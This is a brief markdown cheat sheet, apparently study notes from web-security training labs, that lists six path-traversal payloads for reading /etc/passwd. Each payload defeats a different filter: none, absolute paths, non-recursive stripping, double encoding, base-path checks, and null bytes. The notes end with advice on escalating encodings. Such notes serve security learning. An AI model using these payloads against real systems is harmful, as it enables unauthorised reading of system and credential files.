# Path traversal

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Simple case | `GET /image?filename=` | `../../../etc/passwd` | No sanitisation of traversal sequences |
| Traversal blocked, absolute path | `filename=` | `/etc/passwd` | App strips `../` but accepts absolute paths |
| Sequences stripped non-recursively | `filename=` | `....//....//....//etc/passwd` | One strip pass leaves a valid `../` behind |
| Superfluous URL-decode | `filename=` | `..%252f..%252f..%252fetc/passwd` | Double-encoded `/`; server decodes twice |
| Validation of start of path | `filename=` | `/var/www/images/../../../etc/passwd` | Begins with the expected base dir, then traverses out |
| File extension, null byte | `filename=` | `../../../etc/passwd%00.png` | Null byte truncates the required `.png` suffix |

## Notes

- Escalate encodings: `../` → `..%2f` → `..%252f`; add absolute-path and null-byte tricks as filters appear.
